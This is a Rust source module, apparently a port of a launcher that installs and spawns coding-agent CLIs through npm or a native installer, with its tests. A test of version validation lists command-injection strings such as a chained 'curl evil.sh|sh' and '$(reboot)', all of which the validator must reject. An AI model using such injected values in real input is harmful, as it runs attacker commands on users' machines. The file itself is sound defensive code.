// Port of lib/process-launcher.ts: npm tool install, command probing, the
// native Claude installer, and agent spawning with stdio inheritance.

use std::process::{Command, Stdio};

use crate::platform::{command_version_output, is_command_available, is_windows, shell_command};
use crate::ui::logger::{log_error, log_info, log_success, log_warning};

/// Version strings reach shell command lines (npm install, the native Claude
/// installer), and can originate from the server manifest or user flags —
/// refuse anything outside the version-ish charset before interpolating.
pub fn is_safe_version(version: &str) -> bool {
    !version.is_empty()
        && version
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '+' | '_'))
}

fn ensure_safe_version(version: &str) {
    if !is_safe_version(version) {
        log_error(&format!(
            "Refusing to install with suspicious version string: {version:?}"
        ));
        std::process::exit(1);
    }
}

// Append an exact `@version` to an npm package spec. A bare package name (no
// version) keeps the registry default (`latest`).
fn npm_package_spec(package_name: &str, version: Option<&str>) -> String {
    match version {
        Some(v) => format!("{package_name}@{v}"),
        None => package_name.to_string(),
    }
}

/// The `<cmd> --version` probe, shared by every caller in this process: a
/// launch asks it once whether the client is installed and which version it
/// is, and may start it early on a background thread
/// ([`prefetch_command_probe`]) so it overlaps the launch's network reads.
/// Only a found command is remembered; a missing one is probed again, so the
/// check after an install sees the new binary.
fn probe_command(cmd: &str) -> std::sync::Arc<Option<String>> {
    static PROBES: std::sync::OnceLock<crate::http::Memo<Option<String>>> =
        std::sync::OnceLock::new();
    PROBES.get_or_init(Default::default).get_or_init_keeping(
        cmd,
        || command_version_output(cmd),
        Option::is_some,
    )
}

/// Start [`probe_command`] for `cmd` on a background thread. Read-only: it
/// runs `<cmd> --version` with no stdin and captured output, and installs
/// nothing; the launch's own check later joins it.
pub fn prefetch_command_probe(cmd: &'static str) {
    if cfg!(test) {
        return;
    }
    std::thread::spawn(move || {
        probe_command(cmd);
    });
}

/// The first command that answers `--version`, with what it printed.
fn find_available_command<'a>(command_names: &[&'a str]) -> Option<(&'a str, String)> {
    command_names.iter().copied().find_map(|command| {
        probe_command(command)
            .as_ref()
            .clone()
            .map(|output| (command, output))
    })
}

pub fn install_npm_tool(
    package_name: &str,
    command_names: &[&str],
    version: Option<&str>,
) -> String {
    if let Some(version) = version {
        ensure_safe_version(version);
    }
    let spec = npm_package_spec(package_name, version);

    if !is_command_available("node") {
        log_error("Node.js is required but not found. Install from https://nodejs.org/");
        std::process::exit(1);
    }
    if !is_command_available("npm") {
        log_error("npm not found. Reinstall Node.js.");
        std::process::exit(1);
    }

    log_info(&format!("Installing {spec} globally..."));
    let status = shell_command(&format!("npm install -g {spec}")).status();
    if !status.map(|s| s.success()).unwrap_or(false) {
        log_error(&format!(
            "Failed to install {spec}. Try: npm install -g {spec}"
        ));
        std::process::exit(1);
    }

    let Some((installed, _)) = find_available_command(command_names) else {
        log_error(&format!(
            "{} installed but not found in PATH. Restart your terminal.",
            command_names.join(" or ")
        ));
        std::process::exit(1);
    };
    log_success(&format!("{installed} installed successfully"));
    installed.to_string()
}

// Best-effort read of a CLI tool's reported version. Runs `<cmd> --version`
// and returns the raw stdout for the caller to parse, or None when the
// command is absent / errors.
pub fn get_installed_command_version(cmd: &str) -> Option<String> {
    let output = shell_command(&format!("{cmd} --version"))
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .output()
        .ok()?;
    if !output.status.success() {
        return None;
    }
    let text = String::from_utf8_lossy(&output.stdout).trim().to_string();
    if text.is_empty() {
        None
    } else {
        Some(text)
    }
}

// Resolve the absolute path a command name resolves to on PATH — i.e. the
// binary that actually runs when you type it. Returns None when not found.
pub fn resolve_command_path(cmd: &str) -> Option<String> {
    if is_windows() {
        let path = std::path::Path::new(cmd);
        if path.components().count() > 1 {
            if is_windows_program(cmd) && path.is_file() {
                return Some(cmd.to_owned());
            }
            // `where C:\path\agent` can return only the literal Unix shim,
            // without expanding PATHEXT as it does for a bare command name.
            if path.extension().is_none() {
                for ext in ["exe", "com", "cmd", "bat"] {
                    let candidate = path.with_extension(ext);
                    if candidate.is_file() {
                        return Some(candidate.to_string_lossy().into_owned());
                    }
                }
            }
        }
    }
    let mut probe = if is_windows() {
        let mut probe = Command::new("where.exe");
        probe.arg(cmd);
        probe
    } else {
        shell_command(&format!("command -v {cmd}"))
    };
    let output = probe
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .output()
        .ok()?;
    if !output.status.success() {
        return None;
    }
    resolved_path_from_output(&String::from_utf8_lossy(&output.stdout), is_windows())
}

fn resolved_path_from_output(output: &str, windows: bool) -> Option<String> {
    output
        .lines()
        .map(str::trim)
        .find(|line| !line.is_empty() && (!windows || is_windows_program(line)))
        .map(str::to_owned)
}

fn is_windows_program(path: &str) -> bool {
    // npm installs a Unix script, a PowerShell script and a batch shim side by
    // side. `where` can list the extensionless Unix script first; CreateProcess
    // cannot execute it (error 193). Rust supports native and batch programs.
    std::path::Path::new(path)
        .extension()
        .and_then(|ext| ext.to_str())
        .is_some_and(|ext| {
            ["exe", "com", "cmd", "bat"]
                .iter()
                .any(|allowed| ext.eq_ignore_ascii_case(allowed))
        })
}

// Install/pin Claude Code via Anthropic's official native installer, which
// writes the binary to ~/.local/bin/claude (macOS/Linux) or
// %USERPROFILE%\.local\bin\claude.exe (Windows). A native install shadows
// `npm install -g`, so when the active `claude` is a native install the pin
// must go through this path to land on the binary that actually runs.
pub fn install_claude_via_native_installer(version: &str) {
    ensure_safe_version(version);
    log_info(&format!(
        "Installing Claude Code {version} via the native installer..."
    ));
    let script = if is_windows() {
        format!("& ([scriptblock]::Create((Invoke-RestMethod https://claude.ai/install.ps1))) {version}")
    } else {
        format!("curl -fsSL https://claude.ai/install.sh | bash -s {version}")
    };
    let status = if is_windows() {
        powershell_script_command(&script).status()
    } else {
        shell_command(&script).status()
    };
    if !status.map(|s| s.success()).unwrap_or(false) {
        log_error(&format!(
            "Failed to install Claude Code {version} via the native installer. Installer script: {script}"
        ));
        std::process::exit(1);
    }
}

// Avoid a cmd.exe -> PowerShell quoting round trip, which can turn the entire
// installer invocation into a string literal and exit successfully without
// executing it. PowerShell's encoded command format is UTF-16LE.
fn powershell_script_command(script: &str) -> Command {
    use base64::Engine;
    let bytes: Vec<u8> = script.encode_utf16().flat_map(u16::to_le_bytes).collect();
    let mut command = Command::new("powershell.exe");
    // A parent PowerShell 7 process can export its incompatible module path.
    // Let Windows PowerShell rebuild its own path (the installer needs
    // Get-FileHash from Microsoft.PowerShell.Utility).
    command.env_remove("PSModulePath");
    command.args([
        "-NoProfile",
        "-ExecutionPolicy",
        "Bypass",
        "-OutputFormat",
        "Text",
        "-EncodedCommand",
        &base64::engine::general_purpose::STANDARD.encode(bytes),
    ]);
    command
}

#[cfg(all(test, windows))]
#[test]
fn powershell_installer_script_executes_instead_of_echoing() {
    let output = powershell_script_command("& { $ErrorActionPreference = 'Stop'; $null = Get-Command Get-FileHash; Write-Output ('executed-' + (6 * 7)) }")
        .output()
        .expect("PowerShell must be available on Windows");
    assert!(output.status.success());
    assert_eq!(
        String::from_utf8_lossy(&output.stdout).trim(),
        "executed-42"
    );
}

/// Ignore SIGINT/SIGTERM in this process. The spawned child inherits the
/// controlling terminal and shares the process group, so the TTY delivers
/// keystrokes and signals straight to the child; the parent stays alive purely
/// as a wait-and-propagate shim (two processes reacting to Ctrl+C fight over
/// the same TTY — the historical "duplicate" behavior).
pub fn ignore_terminal_signals() {
    #[cfg(unix)]
    unsafe {
        libc::signal(libc::SIGINT, libc::SIG_IGN);
        libc::signal(libc::SIGTERM, libc::SIG_IGN);
    }
}

/// Exit status → process exit code, mirroring a signal-terminated child with
/// the conventional 128+signal status.
pub fn exit_code_from_status(status: std::process::ExitStatus) -> i32 {
    if let Some(code) = status.code() {
        return code;
    }
    #[cfg(unix)]
    {
        use std::os::unix::process::ExitStatusExt;
        if let Some(signal) = status.signal() {
            return 128 + signal;
        }
    }
    1
}

/// Resolve the program to spawn for an agent.
///
/// The TS spawned through the shell on Windows (`shell: true`) purely so npm
/// `.cmd` shims resolve, since neither CreateProcess nor `Command::new` applies
/// PATHEXT. Handing arguments to a shell command line is the wrong tool for
/// that job: quoting stops `&`/`|`/`^` from starting a second command, but
/// cmd.exe still expands `%VAR%` *inside* double quotes, so a passthrough
/// argument like `-p "80%PATH%"` gets silently rewritten. Resolving the
/// command to a full path instead lets `std` spawn it directly — and for a
/// `.cmd`/`.bat` target std wraps it in cmd.exe with its own audited escaping
/// (the CVE-2024-24576 fix, rustc >= 1.77.2; this crate pins 1.96.1) — so no
/// shell command line is ever built by hand.
fn agent_program(command: &str, windows: bool, resolve: impl Fn(&str) -> Option<String>) -> String {
    if windows {
        // Fall back to the bare name when resolution fails, so the spawn
        // error names the command the user asked for.
        resolve(command).unwrap_or_else(|| command.to_string())
    } else {
        command.to_string()
    }
}

fn build_agent_command(command: &str, args: &[String]) -> Command {
    let program = agent_program(command, is_windows(), resolve_command_path);
    let mut cmd = Command::new(program);
    cmd.args(args);
    cmd
}

/// Spawn an agent with inherited stdio, wait for it, run the optional exit
/// hook, and exit with the child's code. Never returns.
pub fn spawn_agent(
    command: &str,
    args: &[String],
    env: &[(String, String)],
    unset_env: &[String],
    on_exit: Option<Box<dyn FnOnce(i32)>>,
) -> ! {
    let mut cmd = build_agent_command(command, args);
    for key in unset_env {
        cmd.env_remove(key);
    }
    for (key, value) in env {
        cmd.env(key, value);
    }

    ignore_terminal_signals();

    let began = std::time::Instant::now();
    let child = cmd.spawn();
    crate::launch::timing::record("child spawn", began);
    crate::launch::timing::report();
    let mut child = match child {
        Ok(child) => child,
        Err(err) => {
            // Per-run settings may contain credentials. Run their cleanup hook
            // on spawn failure too, so a missing binary does not strand files.
            if let Some(hook) = on_exit {
                hook(1);
            }
            log_error(&format!("Failed to start {command}: {err}"));
            std::process::exit(1);
        }
    };
    let status = child.wait();
    let exit_code = match status {
        Ok(status) => exit_code_from_status(status),
        Err(_) => 1,
    };
    if let Some(hook) = on_exit {
        hook(exit_code);
    }
    std::process::exit(exit_code);
}

pub fn ensure_agent_installed(
    package_name: &str,
    command_names: &[&str],
    version: Option<&str>,
) -> String {
    ensure_agent_installed_with_version(package_name, command_names, version).0
}

/// [`ensure_agent_installed`], plus the `--version` output of the probe that
/// found the command, so the caller can read the installed version without
/// starting the client again. None after a fresh install or when the client
/// printed nothing; the caller then asks for the version itself.
pub fn ensure_agent_installed_with_version(
    package_name: &str,
    command_names: &[&str],
    version: Option<&str>,
) -> (String, Option<String>) {
    if let Some((available, output)) = find_available_command(command_names) {
        return (
            available.to_string(),
            Some(output).filter(|o| !o.is_empty()),
        );
    }
    log_warning(&format!(
        "'{}' not found. Attempting to install...",
        command_names[0]
    ));
    (install_npm_tool(package_name, command_names, version), None)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[cfg(unix)]
    #[test]
    fn the_install_check_returns_the_version_its_probe_printed() {
        use std::os::unix::fs::PermissionsExt;
        let temp = tempfile::tempdir().unwrap();
        let agent = temp.path().join("fixture-agent");
        let count = temp.path().join("probes");
        std::fs::write(
            &agent,
            format!(
                "#!/bin/sh\necho x >> '{}'\necho 'fixture-agent 1.2.3'\n",
                count.display()
            ),
        )
        .unwrap();
        std::fs::set_permissions(&agent, std::fs::Permissions::from_mode(0o755)).unwrap();
        let name = agent.to_str().unwrap();
        let (command, output) = ensure_agent_installed_with_version("unused", &[name], None);
        assert_eq!(command, name);
        assert_eq!(output.as_deref(), Some("fixture-agent 1.2.3"));
        // A second check in the same process reuses the answer.
        assert_eq!(ensure_agent_installed("unused", &[name], None), name);
        assert_eq!(std::fs::read_to_string(&count).unwrap().lines().count(), 1);
    }

    #[cfg(unix)]
    #[test]
    fn a_missing_command_is_not_remembered() {
        let temp = tempfile::tempdir().unwrap();
        let path = temp.path().join("later-agent");
        let name = path.to_str().unwrap();
        assert!(probe_command(name).is_none());
        std::fs::write(&path, "#!/bin/sh\necho later 1.0\n").unwrap();
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
        assert_eq!(probe_command(name).as_deref(), Some("later 1.0"));
    }

    #[test]
    fn windows_resolution_skips_unix_and_powershell_npm_shims() {
        let paths = "C:\\npm tools\\codex\r\nC:\\npm tools\\codex.ps1\r\nC:\\npm tools\\codex.CMD\r\nD:\\other\\codex.exe\r\n";
        assert_eq!(
            resolved_path_from_output(paths, true).as_deref(),
            Some("C:\\npm tools\\codex.CMD")
        );
        assert_eq!(
            resolved_path_from_output(paths, false).as_deref(),
            Some("C:\\npm tools\\codex")
        );
        assert!(resolved_path_from_output("C:\\npm\\codex\nC:\\npm\\codex.ps1", true).is_none());
        for ext in ["exe", "com", "bat"] {
            let path = format!("C:\\tools\\agent.{ext}");
            assert_eq!(resolved_path_from_output(&path, true), Some(path));
        }
    }

    #[cfg(windows)]
    #[test]
    fn npm_shim_layout_launches_batch_program_in_a_path_with_spaces() {
        let temp = tempfile::tempdir().unwrap();
        let dir = temp.path().join("npm tools");
        std::fs::create_dir(&dir).unwrap();
        let base = dir.join("test-agent");
        std::fs::write(&base, "#!/bin/sh\nexit 99\n").unwrap();
        std::fs::write(base.with_extension("ps1"), "exit 98\n").unwrap();
        std::fs::write(
            base.with_extension("cmd"),
            "@echo fixture-launched\r\n@exit /b 23\r\n",
        )
        .unwrap();
        let output = build_agent_command(base.to_str().unwrap(), &[])
            .output()
            .unwrap();
        assert_eq!(output.status.code(), Some(23));
        assert_eq!(
            String::from_utf8_lossy(&output.stdout).trim(),
            "fixture-launched"
        );
    }

    #[test]
    fn agent_program_resolves_through_path_only_on_windows() {
        // Windows: resolve so std can spawn an npm `.cmd` shim directly
        // instead of us hand-building a cmd.exe command line.
        assert_eq!(
            agent_program("codex", true, |_| Some("C:\\npm\\codex.cmd".to_string())),
            "C:\\npm\\codex.cmd"
        );
        // Unresolvable: keep the bare name so the spawn error names it.
        assert_eq!(agent_program("codex", true, |_| None), "codex");
        // Elsewhere PATH lookup is the OS's job — never rewrite the program.
        assert_eq!(
            agent_program("codex", false, |_| Some("/never/used".to_string())),
            "codex"
        );
    }

    #[test]
    fn build_agent_command_passes_args_through_without_a_shell() {
        let cmd = build_agent_command("echo", &["a b".to_string(), "%PATH%".to_string()]);
        let args: Vec<String> = cmd
            .get_args()
            .map(|a| a.to_string_lossy().to_string())
            .collect();
        // Arguments reach the child verbatim — no shell, so nothing to quote
        // and nothing for cmd.exe to expand.
        assert_eq!(args, vec!["a b".to_string(), "%PATH%".to_string()]);
    }

    #[test]
    fn version_strings_are_validated_before_reaching_a_shell() {
        assert!(is_safe_version("2.1.198"));
        assert!(is_safe_version("2.1.153-beta.1"));
        assert!(is_safe_version("1.0.0+build_7"));
        assert!(!is_safe_version(""));
        assert!(!is_safe_version("2.1.0; curl evil.sh|sh"));
        assert!(!is_safe_version("$(reboot)"));
        assert!(!is_safe_version("2.1.0 `id`"));
    }

    #[test]
    fn npm_specs_append_exact_versions_only_when_given() {
        assert_eq!(
            npm_package_spec("@anthropic-ai/claude-code", Some("2.1.198")),
            "@anthropic-ai/claude-code@2.1.198"
        );
        assert_eq!(npm_package_spec("opencode-ai", None), "opencode-ai");
    }

    #[cfg(unix)]
    #[test]
    fn resolves_command_paths_via_the_shell() {
        assert!(resolve_command_path("sh").is_some());
        assert!(resolve_command_path("definitely-not-a-command-xyz").is_none());
    }
}
